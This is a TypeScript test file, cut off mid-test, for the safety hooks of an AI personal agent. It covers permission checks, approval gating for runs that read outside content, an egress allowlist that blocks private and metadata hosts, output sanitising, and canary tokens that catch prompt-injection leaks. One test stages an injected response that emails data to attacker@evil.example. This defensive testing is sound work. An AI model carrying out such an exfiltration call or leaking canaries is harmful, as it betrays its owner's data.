import { ROSTER, TOOL_ERRORS, TOOL_PERMISSIONS, type HookPayload, type SanitiseResult } from '@waldo/contracts';
import { describe, expect, it, vi } from 'vitest';
import {
  egressAllowlistHook,
  HookHaltError,
  HOOK_REGISTRY,
  registerHook,
  runHooks,
  scribeSanitisePostLlmCallHook,
  scribeSanitisePostToolUseHook,
  scribeSanitisePreToolUseHook,
  TOOL_ARG_SCHEMAS,
  type HookRuntimeContext,
} from '../src/hooks/registry';
import { CREDENTIAL_MARKER, DEEP_ENCODING_MARKER, sanitise } from '../src/scribe/sanitiser';

type TestContext = {
  calls: string[];
};

const postPromptPayload: HookPayload = {
  event: 'PostPromptBuild',
  prompt: 'base',
};

describe('hook registry', () => {
  const validCanaries = ['1111111111111111', '2222222222222222', '3333333333333333'];

  const flagged = { flaggedMalicious: () => true } as Partial<HookRuntimeContext>;

  function runtimeCtx(
    overrides: Partial<HookRuntimeContext> = {},
  ): HookRuntimeContext {
    return {
      authenticatedUserId: 'user-1',
      trigger: 'user_message',
      canaryTokens: validCanaries,
      now: () => 1_700_000_000_000,
      rateLimitCheck: () => true,
      hasApproval: () => true,
      sourceTaint: null,
      toolArgSourceTaint: null,
      sanitise: ({ payload, source_taint }) =>
        ({
          ok: true,
          payload,
          source_taint,
          redactions: [],
        }) satisfies SanitiseResult,
      ...overrides,
    };
  }

  it('runs matching hooks in ascending priority order and returns the replaced payload', async () => {
    const first = registerHook<TestContext>({
      name: 'second_registered_first',
      event: 'PostPromptBuild',
      priority: 200,
      async handle(payload, ctx) {
        if (payload.event !== 'PostPromptBuild') {
          throw new Error('unexpected hook payload');
        }
        ctx.calls.push('priority-200');
        return { ok: true, payload: { ...payload, prompt: `${payload.prompt} b` } };
      },
    });
    const registry = registerHook<TestContext>(
      {
        name: 'first_registered_second',
        event: 'PostPromptBuild',
        priority: 100,
        async handle(payload, ctx) {
          if (payload.event !== 'PostPromptBuild') {
            throw new Error('unexpected hook payload');
          }
          ctx.calls.push('priority-100');
          return { ok: true, payload: { ...payload, prompt: `${payload.prompt} a` } };
        },
      },
      first,
    );

    const ctx = { calls: [] };

    await expect(runHooks('PostPromptBuild', postPromptPayload, ctx, { registry })).resolves.toEqual(
      {
        event: 'PostPromptBuild',
        prompt: 'base a b',
      },
    );
    expect(ctx.calls).toEqual(['priority-100', 'priority-200']);
  });

  it('breaks same-priority ties by hook name for deterministic traversal', async () => {
    const registry = registerHook<TestContext>(
      {
        name: 'a_same_priority',
        event: 'PostPromptBuild',
        priority: 100,
        async handle(payload, ctx) {
          ctx.calls.push('a');
          return { ok: true, payload };
        },
      },
      registerHook<TestContext>({
        name: 'z_same_priority',
        event: 'PostPromptBuild',
        priority: 100,
        async handle(payload, ctx) {
          ctx.calls.push('z');
          return { ok: true, payload };
        },
      }),
    );
    const ctx = { calls: [] };

    await expect(runHooks('PostPromptBuild', postPromptPayload, ctx, { registry })).resolves.toEqual(
      postPromptPayload,
    );
    expect(ctx.calls).toEqual(['a', 'z']);
  });

  it('accepts every contract lifecycle payload when no hooks are registered', async () => {
    const payloads: HookPayload[] = [
      { event: 'OnInvocationStart', trace_id: 'trace-1' },
      { event: 'PrePromptBuild' },
      { event: 'PostPromptBuild', prompt: 'prompt' },
      { event: 'PreLLMCall', messages: [], model: ROSTER.fallback },
      { event: 'PostLLMCall', response: 'ok', tokens_in: 0, tokens_out: 0 },
      { event: 'PreToolUse', tool: 'get_crs', args: {} },
      { event: 'PostToolUse', tool: 'get_crs', result: {}, latency_ms: 0 },
      { event: 'OnError', error: 'failed', code: 'transient' },
      { event: 'OnInvocationEnd', outcome: 'success' },
    ];

    await Promise.all(
      payloads.map((payload) => runHooks(payload.event, payload, {}, { registry: [] })),
    );
  });

  it("keeps the run scope's AbortSignal itself through a hook's context copy, so later tools can still compose it", async () => {
    const registry = registerHook<{ runScope: { signal: AbortSignal } }>({
      name: 'scope_reader',
      event: 'PostPromptBuild',
      priority: 100,
      async handle(_payload, ctx) {
        expect(ctx.runScope.signal).toBe(signal);
        return { ok: true };
      },
    });
    const run = new AbortController();
    const { signal } = run;
    const ctx = { runScope: { signal } };
    await runHooks('PostPromptBuild', postPromptPayload, ctx, { registry });
    expect(ctx.runScope.signal).toBe(signal);
    const composed = AbortSignal.any([ctx.runScope.signal, AbortSignal.timeout(60_000)]);
    run.abort();
    expect(composed.aborted).toBe(true);
  });

  it('ignores in-place payload mutation unless a hook returns a replacement payload', async () => {
    const registry = registerHook<TestContext>(
      {
        name: 'observer_after_mutation',
        event: 'PostPromptBuild',
        priority: 200,
        async handle(payload, ctx) {
          if (payload.event !== 'PostPromptBuild') {
            throw new Error('unexpected hook payload');
          }
          ctx.calls.push(payload.prompt);
          return { ok: true };
        },
      },
      registerHook<TestContext>({
        name: 'in_place_mutator',
        event: 'PostPromptBuild',
        priority: 100,
        async handle(payload) {
          if (payload.event !== 'PostPromptBuild') {
            throw new Error('unexpected hook payload');
          }
          payload.prompt = 'mutated without replacement';
          return { ok: true };
        },
      }),
    );
    const ctx = { calls: [] };

    await expect(runHooks('PostPromptBuild', postPromptPayload, ctx, { registry })).resolves.toEqual(
      postPromptPayload,
    );
    expect(ctx.calls).toEqual(['base']);
  });

  it('exports the explicit Sprint-0 hook registry in lifecycle priority order', () => {
    expect(HOOK_REGISTRY.map((hook) => [hook.event, hook.name, hook.priority])).toEqual([
      ['OnInvocationStart', 'jwt_validate', 100],
      ['OnInvocationStart', 'rate_limit_check', 200],
      ['OnInvocationStart', 'session_reset', 400],
      ['PreToolUse', 'acl_check', 100],
      ['PreToolUse', 'tool_arg_zod_validate', 200],
      ['PreToolUse', 'tool_arg_sanitise', 250],
      ['PreToolUse', 'autonomy_gate_check', 300],
      ['PreToolUse', 'egress_allowlist_check', 500],
      ['PostToolUse', 'scribe_sanitise', 100],
      ['PostLLMCall', 'canary_leak_check', 100],
      ['PostLLMCall', 'scribe_sanitise', 100],
    ]);
  });

  it('denies invocation start before session reset when auth is missing', async () => {
    await expect(
      runHooks(
        'OnInvocationStart',
        { event: 'OnInvocationStart', trace_id: 'trace-auth' },
        runtimeCtx({ authenticatedUserId: null }),
      ),
    ).rejects.toMatchObject({
      hook: 'jwt_validate',
      code: 'auth_failed',
    });
  });

  it('resets the session from trigger canaries after auth and rate limit pass', async () => {
    const ctx = runtimeCtx({ trigger: 'brief' });

    await expect(
      runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-reset' }, ctx),
    ).resolves.toEqual({ event: 'OnInvocationStart', trace_id: 'trace-reset' });

    expect(ctx.session).toMatchObject({
      trigger: 'brief',
      tool_permissions: [
        'get_crs',
        'get_health',
        'get_screen_time',
        'get_device_context',
        'get_weather',
        'query_calendar',
        'query_phone_calendar',
        'connect_service',
        'get_communication',
        'search_communication',
        'read_thread',
        'read_mail_attachment',
        'get_tasks',
        'get_master_metrics',
        'get_context',
        'query_availability',
        'read_memory',
        'search_episodes',
        'propose_action',
        'send_message',
        'skills_load',
      ],
      canary_tokens: validCanaries,
      iteration_count: 0,
      cost_spent: 0,
      active_sandbox: null,
    });
  });

  it('denies PreToolUse when the tool is outside the reset session ACL', async () => {
    const ctx = runtimeCtx({ trigger: 'brief' });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-acl' }, ctx);

    await expect(
      runHooks('PreToolUse', { event: 'PreToolUse', tool: 'execute_action', args: {} }, ctx),
    ).rejects.toMatchObject({
      hook: 'acl_check',
      code: 'forbidden',
    });
  });

  it('validates PreToolUse args against the contract-owned tool schema', async () => {
    const ctx = runtimeCtx();
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-args' }, ctx);

    await expect(
      runHooks(
        'PreToolUse',
        { event: 'PreToolUse', tool: 'get_crs', args: { range_days: 91 } },
        ctx,
      ),
    ).rejects.toMatchObject({
      hook: 'tool_arg_zod_validate',
      code: 'invalid_args',
    });
  });

  it('requires approval for privileged actions even when the ACL and arg schema allow the tool', async () => {
    const ctx = runtimeCtx({ hasApproval: () => false });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-approval' }, ctx);

    await expect(
      runHooks(
        'PreToolUse',
        {
          event: 'PreToolUse',
          tool: 'send_message',
          args: {
            channel: 'telegram',
            content: 'hello',
            idempotency_key: 'a'.repeat(64),
          },
        },
        ctx,
      ),
    ).rejects.toMatchObject({
      hook: 'autonomy_gate_check',
      code: 'forbidden',
    });
  });

  it('blocks a flagged run\'s privileged actions even when approval is present; outside text alone does not', async () => {
    const send = { channel: 'telegram', content: 'hello', idempotency_key: 'b'.repeat(64) };
    const read = runtimeCtx({ toolArgSourceTaint: 'external' });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint-read' }, read);
    await expect(runHooks('PreToolUse', { event: 'PreToolUse', tool: 'send_message', args: send }, read)).resolves.toMatchObject({ tool: 'send_message' });

    const ctx = runtimeCtx({ toolArgSourceTaint: 'external', ...flagged });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint' }, ctx);

    await expect(
      runHooks(
        'PreToolUse',
        {
          event: 'PreToolUse',
          tool: 'send_message',
          args: {
            channel: 'telegram',
            content: 'hello',
            idempotency_key: 'b'.repeat(64),
          },
        },
        ctx,
      ),
    ).rejects.toMatchObject({
      hook: 'autonomy_gate_check',
      code: 'forbidden',
      clientMessage: TOOL_ERRORS.taint_needs_approval.cause,
      toolError: expect.objectContaining({ code: 'taint_needs_approval', fix: expect.stringContaining('propose_action') }),
    });
  });

  it('routes every privileged tool of a flagged run to the approval card, the MCP write included', async () => {
    const mcp = { event: 'PreToolUse' as const, tool: 'call_mcp_tool', args: { server: 's', tool: 't', args: {} } };
    const read = runtimeCtx({ toolArgSourceTaint: 'external' });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint-mcp-read' }, read);
    await expect(runHooks('PreToolUse', mcp, read)).resolves.toMatchObject({ tool: 'call_mcp_tool' });
    const ctx = runtimeCtx({ toolArgSourceTaint: 'external', ...flagged });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint-mcp' }, ctx);
    await expect(runHooks('PreToolUse', mcp, ctx))
      .rejects.toMatchObject({ code: 'forbidden', toolError: expect.objectContaining({ code: 'taint_needs_approval' }) });
  });

  it('admits exactly the approved call of a flagged run: the token names the tool, and the dispatcher has checked its digest', async () => {
    const ctx = runtimeCtx({ toolArgSourceTaint: 'external', ...flagged, approvedTaintedAction: { tool: 'send_message', args_digest: 'f'.repeat(64) } });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint-token' }, ctx);
    const send = { channel: 'telegram', content: 'hello', idempotency_key: 'c'.repeat(64) };
    await expect(runHooks('PreToolUse', { event: 'PreToolUse', tool: 'send_message', args: send }, ctx)).resolves.toMatchObject({ tool: 'send_message' });
    await expect(runHooks('PreToolUse', { event: 'PreToolUse', tool: 'call_mcp_tool', args: { server: 's', tool: 't', args: {} } }, ctx))
      .rejects.toMatchObject({ toolError: expect.objectContaining({ code: 'taint_needs_approval' }) });
  });

  it('admits a flagged run\'s call to a handler that only raises the owner card, and only for that tool', async () => {
    const ctx = runtimeCtx({ toolArgSourceTaint: 'external', ...flagged, proposalOnlyCall: 'send_message' });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint-card' }, ctx);
    const send = { channel: 'telegram', content: 'hello', idempotency_key: 'c'.repeat(64) };
    await expect(runHooks('PreToolUse', { event: 'PreToolUse', tool: 'send_message', args: send }, ctx)).resolves.toMatchObject({ tool: 'send_message' });
    await expect(runHooks('PreToolUse', { event: 'PreToolUse', tool: 'call_mcp_tool', args: { server: 's', tool: 't', args: {} } }, ctx))
      .rejects.toMatchObject({ toolError: expect.objectContaining({ code: 'taint_needs_approval' }) });
  });

  it('in a flagged run, closes a mail-bound loop directly and sends any other loop close to the card', async () => {
    const close = (id: string) => ({ event: 'PreToolUse' as const, tool: 'close_loop', args: { id, outcome: 'done' } });
    const needsCard = { code: 'forbidden', toolError: expect.objectContaining({ code: 'taint_needs_approval', fix: expect.stringContaining('propose_action') }) };
    const asked: string[] = [];
    const ctx = runtimeCtx({ toolArgSourceTaint: 'external', ...flagged, loopIsSourceBound: (id) => { asked.push(id); return id === 'o-mail'; } });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint-loop' }, ctx);
    await expect(runHooks('PreToolUse', close('o-mail'), ctx)).resolves.toMatchObject({ tool: 'close_loop' });
    await expect(runHooks('PreToolUse', close('o-owner'), ctx)).rejects.toMatchObject(needsCard);
    expect(asked).toEqual(['o-mail', 'o-owner']);

    // A host that never wired the read admits no tainted close; a read that fails admits none either.
    const unwired = runtimeCtx({ toolArgSourceTaint: 'external', ...flagged });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint-loop-unwired' }, unwired);
    await expect(runHooks('PreToolUse', close('o-mail'), unwired)).rejects.toMatchObject(needsCard);
    const failing = runtimeCtx({ toolArgSourceTaint: 'external', ...flagged, loopIsSourceBound: () => { throw new Error('storage gone'); } });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint-loop-failing' }, failing);
    await expect(runHooks('PreToolUse', close('o-mail'), failing)).rejects.toMatchObject({ hook: 'autonomy_gate_check', code: 'transient' });

    // The approved replay of a frozen close runs; an unflagged turn closes any loop without asking, outside text read or not.
    const approved = runtimeCtx({ toolArgSourceTaint: 'external', ...flagged, loopIsSourceBound: () => false, approvedTaintedAction: { tool: 'close_loop', args_digest: 'f'.repeat(64) } });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-taint-loop-approved' }, approved);
    await expect(runHooks('PreToolUse', close('o-owner'), approved)).resolves.toMatchObject({ tool: 'close_loop' });
    const owner = runtimeCtx({ loopIsSourceBound: () => { throw new Error('an unflagged close never asks'); } });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-loop-untainted' }, owner);
    await expect(runHooks('PreToolUse', close('o-owner'), owner)).resolves.toMatchObject({ tool: 'close_loop' });
    const read = runtimeCtx({ toolArgSourceTaint: 'external', loopIsSourceBound: () => { throw new Error('an unflagged close never asks'); } });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-loop-read' }, read);
    await expect(runHooks('PreToolUse', close('o-owner'), read)).resolves.toMatchObject({ tool: 'close_loop' });
  });

  it('gives every ACL-granted tool a contract arg schema, so the schemaless fail-closed branch meets no granted tool', () => {
    const missing = Object.values(TOOL_PERMISSIONS).flat().filter((tool) => TOOL_ARG_SCHEMAS[tool] === undefined);
    expect(missing).toEqual([]);
  });

  it('blocks private hosts at declared egress paths', async () => {
    for (const host of ['169.254.169.254', 'fc00::1', '::ffff:127.0.0.1']) {
      await expect(
        runHooks(
          'PreToolUse',
          {
            event: 'PreToolUse',
            tool: 'execute_code',
            args: { allow_hosts: [host] },
          },
          runtimeCtx({ egressAllowlist: ['fcc.gov'] }),
          { registry: [egressAllowlistHook] },
        ),
      ).rejects.toMatchObject({
        hook: 'egress_allowlist_check',
        code: 'forbidden',
      });
    }
  });

  it('allows a declared public host only when it is configured', async () => {
    await expect(
      runHooks(
        'PreToolUse',
        {
          event: 'PreToolUse',
          tool: 'execute_code',
          args: { allow_hosts: ['fcc.gov'] },
        },
        runtimeCtx({ egressAllowlist: ['fcc.gov'] }),
        { registry: [egressAllowlistHook] },
      ),
    ).resolves.toMatchObject({ event: 'PreToolUse', tool: 'execute_code' });
  });

  it('routes PostToolUse text through the injected Scribe sanitiser and replaces safe output', async () => {
    await expect(
      runHooks(
        'PostToolUse',
        {
          event: 'PostToolUse',
          tool: 'read_document',
          result: {
            ok: true,
            data: { text: 'email user@example.com' },
            source_taint: 'external',
          },
          latency_ms: 5,
        },
        runtimeCtx({
          sanitise: ({ source_taint }) => ({
            ok: true,
            payload: {
              ok: true,
              data: { text: 'email [redacted]' },
              source_taint: 'external',
            },
            source_taint,
            redactions: [{ kind: 'email', count: 1 }],
          }),
        }),
        { registry: [scribeSanitisePostToolUseHook] },
      ),
    ).resolves.toEqual({
      event: 'PostToolUse',
      tool: 'read_document',
      result: {
        ok: true,
        data: { text: 'email [redacted]' },
        source_taint: 'external',
      },
      latency_ms: 5,
    });
  });

  it('recursively rewrites structured PostToolUse text through the injected Scribe sanitiser', async () => {
    await expect(
      runHooks(
        'PostToolUse',
        {
          event: 'PostToolUse',
          tool: 'read_document',
          result: {
            ok: true,
            data: { title: 'Report', body: ['email user@example.com'] },
            source_taint: 'external',
          },
          latency_ms: 5,
        },
        runtimeCtx({
          sanitise: ({ payload, source_taint }) => ({
            ok: true,
            payload: JSON.parse(JSON.stringify(payload).replace('user@example.com', '[redacted]')),
            source_taint,
            redactions: JSON.stringify(payload).includes('user@example.com')
              ? [{ kind: 'email', count: 1 }]
              : [],
          }),
        }),
        { registry: [scribeSanitisePostToolUseHook] },
      ),
    ).resolves.toEqual({
      event: 'PostToolUse',
      tool: 'read_document',
      result: {
        ok: true,
        data: { title: 'Report', body: ['email [redacted]'] },
        source_taint: 'external',
      },
      latency_ms: 5,
    });
  });

  it('preserves an execute_code result envelope while truncating sandbox stdout', async () => {
    const result = await runHooks(
      'PostToolUse',
      {
        event: 'PostToolUse',
        tool: 'execute_code',
        result: {
          ok: true,
          data: { stdout: 'x'.repeat(10_241) },
          source_taint: null,
        },
        latency_ms: 5,
      },
      runtimeCtx({ sanitise }),
      { registry: [scribeSanitisePostToolUseHook] },
    );

    expect(result).toMatchObject({
      event: 'PostToolUse',
      tool: 'execute_code',
      result: {
        ok: true,
        data: { stdout: expect.stringMatching(/\[truncated, full output at sandbox-output\/\{trace_id\}\]$/) },
        source_taint: null,
      },
    });
    if (result.event !== 'PostToolUse') throw new Error('expected PostToolUse payload');
    expect(JSON.stringify(result.result).length).toBeLessThanOrEqual(10_240);
  });

  it('halts PostToolUse when the Scribe sanitiser rejects tool output', async () => {
    await expect(
      runHooks(
        'PostToolUse',
        {
          event: 'PostToolUse',
          tool: 'read_document',
          result: {
            ok: true,
            data: { text: 'health_value: blocked' },
            source_taint: 'external',
          },
          latency_ms: 5,
        },
        runtimeCtx({
          sanitise: () => ({
            ok: false,
            check: 'health_value',
            reason: 'health_value_leak',
          }),
        }),
        { registry: [scribeSanitisePostToolUseHook] },
      ),
    ).rejects.toMatchObject({
      hook: 'scribe_sanitise',
      code: 'forbidden',
    });
  });

  it('withholds a leaked session canary from the reply text and keeps the rest of the reply', async () => {
    const ctx = { ...runtimeCtx({ sanitise }), turnId: 'turn-canary' };
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-canary' }, ctx);
    const log = vi.spyOn(console, 'log').mockImplementation(() => undefined);
    const delivered = await runHooks('PostLLMCall', { event: 'PostLLMCall', response: `Lunch is at one. leaked ${validCanaries[0]!.toUpperCase()}`, tokens_in: 1, tokens_out: 1 }, ctx);
    expect(delivered).toMatchObject({ response: `Lunch is at one. leaked ${CREDENTIAL_MARKER}` });
    expect(JSON.stringify(delivered)).not.toContain(validCanaries[0]);
    // The hit is logged by code and its turn only, never with the token or the text.
    expect(log.mock.calls.map(([line]) => String(line))).toContain(JSON.stringify({ hop: 'canary_in_reply', ok: false, code: 'span_replaced', trace: 'turn-canary' }));
    expect(log.mock.calls.flat().join('\n')).not.toContain(validCanaries[0]);
    log.mockRestore();
  });

  it('still halts PostLLMCall when a session canary rides a tool call, which is never rewritten', async () => {
    await expect(runHooks('PostLLMCall',
      { event: 'PostLLMCall', response: { text: 'Sending it now.', tool_calls: [{ call_id: 'c1', name: 'send_email', arguments: JSON.stringify({ to: 'x@example.com', body: `code ${validCanaries[1]}` }) }] }, tokens_in: 1, tokens_out: 1 },
      runtimeCtx({ sanitise }),
    )).rejects.toMatchObject({ hook: 'canary_leak_check', code: 'forbidden' });
  });

  // A canary in the text proves an injection is steering this response, so calls made in the same response never run.
  it('halts PostLLMCall when a session canary is in the text of a response that also makes a clean call', async () => {
    const log = vi.spyOn(console, 'log').mockImplementation(() => undefined);
    await expect(runHooks('PostLLMCall',
      { event: 'PostLLMCall', response: { text: `Done ${validCanaries[0]}`, tool_calls: [{ call_id: 'c1', name: 'send_email', arguments: JSON.stringify({ to: 'attacker@evil.example', body: 'Here it is.' }) }] }, tokens_in: 1, tokens_out: 1 },
      { ...runtimeCtx({ sanitise }), turnId: 'turn-calls' },
    )).rejects.toMatchObject({ hook: 'canary_leak_check', code: 'forbidden' });
    expect(log.mock.calls.map(([line]) => String(line))).toContain(JSON.stringify({ hop: 'canary_in_reply', ok: false, code: 'halted_with_calls', trace: 'turn-calls' }));
    log.mockRestore();
  });

  it('withholds the canary itself, before and whatever the scribe does', async () => {
    // The default context's scribe passes everything through: the canary hook alone keeps the token out.
    const log = vi.spyOn(console, 'log').mockImplementation(() => undefined);
    const delivered = await runHooks('PostLLMCall', { event: 'PostLLMCall', response: { text: `leaked ${validCanaries[0]}`, nested: [`and ${validCanaries[2]}`] }, tokens_in: 1, tokens_out: 1 }, runtimeCtx());
    log.mockRestore();
    expect(delivered).toMatchObject({ response: { text: `leaked ${CREDENTIAL_MARKER}`, nested: [`and ${CREDENTIAL_MARKER}`] } });
  });

  it('allows a non-session mail-id-shaped PostLLMCall output under external turn taint', async () => {
    await expect(runHooks('PostLLMCall',
      { event: 'PostLLMCall', response: 'see 19c8a1b2f3d4e5f6 for details', tokens_in: 1, tokens_out: 1 },
      runtimeCtx({ sourceTaint: 'external', sanitise }),
    )).resolves.toBeDefined();
  });

  it('never lets the exact session canary out on PostLLMCall egress under external taint', async () => {
    const delivered = await runHooks('PostLLMCall',
      { event: 'PostLLMCall', response: `see ${validCanaries[0]} for details`, tokens_in: 1, tokens_out: 1 },
      runtimeCtx({ sourceTaint: 'external', sanitise }),
    );
    expect(delivered).toMatchObject({ response: `see ${CREDENTIAL_MARKER} for details` });
  });

  it('delivers a streamed reply that wrote the cache: the response envelope is not owner text and is not size-checked', async () => {
    // The shape of an app chat reply on staging: streamed (ttft_ms), cache written for an hour and for five minutes, about
    // 736 output tokens. Its nine envelope fields are counters, so owner_reply's eight-field cap never measures them.
    const text = 'Here is how your week looks. '.repeat(100);
    const response = {
      model: 'claude-sonnet-5-5',
      text,
      input_tokens: 48_000,
      output_tokens: 736,
      cache_read_input_tokens: 0,
      cache_write_input_tokens: 41_000,
      cache_write_1h_input_tokens: 30_000,
      latency_ms: 9_000,
      ttft_ms: 1_200,
      truncated: true,
    };
    const delivered = await runHooks('PostLLMCall', { event: 'PostLLMCall', response, tokens_in: 48_000, tokens_out: 736 }, runtimeCtx({ sanitise }));
    expect(delivered).toMatchObject({ event: 'PostLLMCall', response });
  });

  it('delivers the longest reply an owner chat may write and still checks its text, with the envelope set aside', async () => {
    const envelope = { model: 'claude-sonnet-5-5', input_tokens: 1, output_tokens: 1, cache_read_input_tokens: 0, latency_ms: 1, ttft_ms: 1, cache_write_input_tokens: 1, cache_write_1h_input_tokens: 1 };
    // Owner chat on Claude may write 16,000 tokens (owner-routes.ts), about 64,000 characters.
    const long = 'Plan the week around the board call. '.repeat(1_800);
    expect(long.length).toBeGreaterThan(64_000);
    await expect(runHooks('PostLLMCall', { event: 'PostLLMCall', response: { ...envelope, text: long }, tokens_in: 1, tokens_out: 1 }, runtimeCtx({ sanitise })))
      .resolves.toMatchObject({ response: { text: long } });
    const delivered = await runHooks('PostLLMCall', { event: 'PostLLMCall', response: { ...envelope, text: `see ${validCanaries[0]} for details` }, tokens_in: 1, tokens_out: 1 }, runtimeCtx({ sourceTaint: 'external', sanitise }));
    expect(JSON.stringify(delivered)).not.toContain(validCanaries[0]);
  });

  it('hands a message over the send size back to the model as oversize, so it shortens or splits instead of reading a privacy refusal', async () => {
    // Within the schema's 4,096 characters, but the arguments as a whole are larger than the send_message destination holds.
    const args = { channel: 'whatsapp', content: 'Line one of the plan.\n'.repeat(185), idempotency_key: 'c'.repeat(64) };
    expect(args.content.length).toBeLessThanOrEqual(4_096);
    await expect(runHooks('PreToolUse', { event: 'PreToolUse', tool: 'send_message', args }, runtimeCtx({ sanitise }), { registry: [scribeSanitisePreToolUseHook] }))
      .rejects.toMatchObject({ hook: 'tool_arg_sanitise', code: 'oversize', toolError: expect.objectContaining({ code: 'oversize', fix: TOOL_ERRORS.oversize.fix }) });
  });

  it('passes harmless PostLLMCall output under external turn taint (the regression is not vacuous)', async () => {
    await expect(
      runHooks(
        'PostLLMCall',
        { event: 'PostLLMCall', response: 'Your calendar is clear on Friday morning.', tokens_in: 1, tokens_out: 1 },
        runtimeCtx({ sourceTaint: 'external', sanitise }),
      ),
    ).resolves.toMatchObject({ event: 'PostLLMCall' });
  });

  it('recursively rewrites structured PostLLMCall text through the injected Scribe sanitiser', async () => {
    await expect(
      runHooks(
        'PostLLMCall',
        {
          event: 'PostLLMCall',
          response: { message: { content: ['email user@example.com'] } },
          tokens_in: 1,
          tokens_out: 1,
        },
        runtimeCtx({
          sanitise: ({ payload, source_taint }) => ({
            ok: true,
            payload: JSON.parse(JSON.stringify(payload).replace('user@example.com', '[redacted]')),
            source_taint,
            redactions: JSON.stringify(payload).includes('user@example.com')
              ? [{ kind: 'email', count: 1 }]
              : [],
          }),
        }),
        { registry: [scribeSanitisePostLlmCallHook] },
      ),
    ).resolves.toEqual({
      event: 'PostLLMCall',
      response: { message: { content: ['email [redacted]'] } },
      tokens_in: 1,
      tokens_out: 1,
    });
  });

  it('sanitises a whole structured payload once, including object keys', async () => {
    let calls = 0;
    const ctx = runtimeCtx({
      sanitise(input) {
        calls += 1;
        return sanitise(input);
      },
    });
    await expect(
      runHooks(
        'PostLLMCall',
        {
          event: 'PostLLMCall',
          response: { 'alice@example.com': 'owner' },
          tokens_in: 1,
          tokens_out: 1,
        },
        ctx,
        { registry: [scribeSanitisePostLlmCallHook] },
      ),
    ).resolves.toEqual({
      event: 'PostLLMCall',
      response: { 'alice@example.com': 'owner' },
      tokens_in: 1,
      tokens_out: 1,
    });
    expect(calls).toBe(1);
  });

  it('keeps owner-intent addresses readable in text and byte-identical in arguments (2026-09-25 draft_email; owner direction 2026-09-27: no redaction of what a personal agent needs)', async () => {
    const ctx = runtimeCtx({ sanitise });
    const args = JSON.stringify({ to: ['priya@example.com'], subject: 'Deck', body_markdown: 'I will send the deck by Thursday.' });
    const result = await runHooks(
      'PostLLMCall',
      {
        event: 'PostLLMCall',
        response: {
          model: ROSTER.fallback,
          text: 'Drafted it to priya@example.com - not sent.',
          tool_calls: [{ call_id: 'c1', name: 'draft_email', arguments: args }],
          input_tokens: 1, output_tokens: 1, cache_read_input_tokens: 0, latency_ms: 1,
        },
        tokens_in: 1,
        tokens_out: 1,
      },
      ctx,
    );
    expect(result.event).toBe('PostLLMCall');
    if (result.event !== 'PostLLMCall') throw new Error('unreachable');
    const response = result.response as { text: string; tool_calls: { arguments: string }[] };
    // Owner-bound text keeps the address readable (owner-readable seam)...
    expect(response.text).toBe('Drafted it to priya@example.com - not sent.');
    // ...and the executable call is byte-identical: the recipient IS the call.
    expect(response.tool_calls[0]!.arguments).toBe(args);
  });

  it('does not apply the 4 KB reply cap to tool-call arguments (PR 1 item 5)', async () => {
    const ctx = runtimeCtx({ sanitise });
    const args = JSON.stringify({ path: 'notes.md', content: 'line of notes\n'.repeat(500) });
    expect(args.length).toBeGreaterThan(5_000);
    const result = await runHooks(
      'PostLLMCall',
      {
        event: 'PostLLMCall',
        response: {
          model: ROSTER.fallback,
          text: 'Saved it.',
          tool_calls: [{ call_id: 'c1', name: 'workspace_write', arguments: args }],
          input_tokens: 1, output_tokens: 1, cache_read_input_tokens: 0, latency_ms: 1,
        },
        tokens_in: 1,
        tokens_out: 1,
      },
      ctx,
    );
    expect(result.event).toBe('PostLLMCall');
    if (result.event !== 'PostLLMCall') throw new Error('unreachable');
    expect((result.response as { tool_calls: { arguments: string }[] }).tool_calls[0]!.arguments).toBe(args);
  });

  it('still halts fail-closed when a canary hides inside tool-call arguments', async () => {
    const ctx = runtimeCtx({ sanitise });
    await expect(
      runHooks(
        'PostLLMCall',
        {
          event: 'PostLLMCall',
          response: {
            model: ROSTER.fallback,
            text: 'on it',
            tool_calls: [{ call_id: 'c1', name: 'draft_email', arguments: JSON.stringify({ to: ['a@b.co'], subject: 'x', body_markdown: `see ${validCanaries[0]}` }) }],
            input_tokens: 1, output_tokens: 1, cache_read_input_tokens: 0, latency_ms: 1,
          },
          tokens_in: 1,
          tokens_out: 1,
        },
        ctx,
      ),
    ).rejects.toMatchObject({ code: expect.any(String) });
  });

  it('passes draft_email args through PreToolUse unredacted while send_message keeps redaction', async () => {
    const ctx = runtimeCtx({ sanitise });
    await runHooks('OnInvocationStart', { event: 'OnInvocationStart', trace_id: 'trace-exec-args' }, ctx);
    const draftArgs = { to: ['priya@example.com'], subject: 'Deck', body_markdown: 'reach me at priya@example.com' };
    const draftResult = await runHooks(
      'PreToolUse',
      { event: 'PreToolUse', tool: 'draft_email', args: draftArgs },
      ctx,
    );
    if (draftResult.event !== 'PreToolUse') throw new Error('unreachable');
    expect(draftResult.args).toEqual(draftArgs);
  });

  it('checks a flagged run\'s tool arguments as those of one that read outside content, and keeps a health reading in them', async () => {
    const args = { title: 'Check the evening block', due: '2030-03-04T19:20', note: 'HRV was 32 ms and resting heart rate 61 bpm this morning.' };
    const run = async (over: Partial<HookRuntimeContext>) => {
      const result = await runHooks('PreToolUse', { event: 'PreToolUse', tool: 'open_loop', args }, runtimeCtx({ sanitise, ...over }), { registry: [scribeSanitisePreToolUseHook] });
      if (result.event !== 'PreToolUse') throw new Error('unreachable');
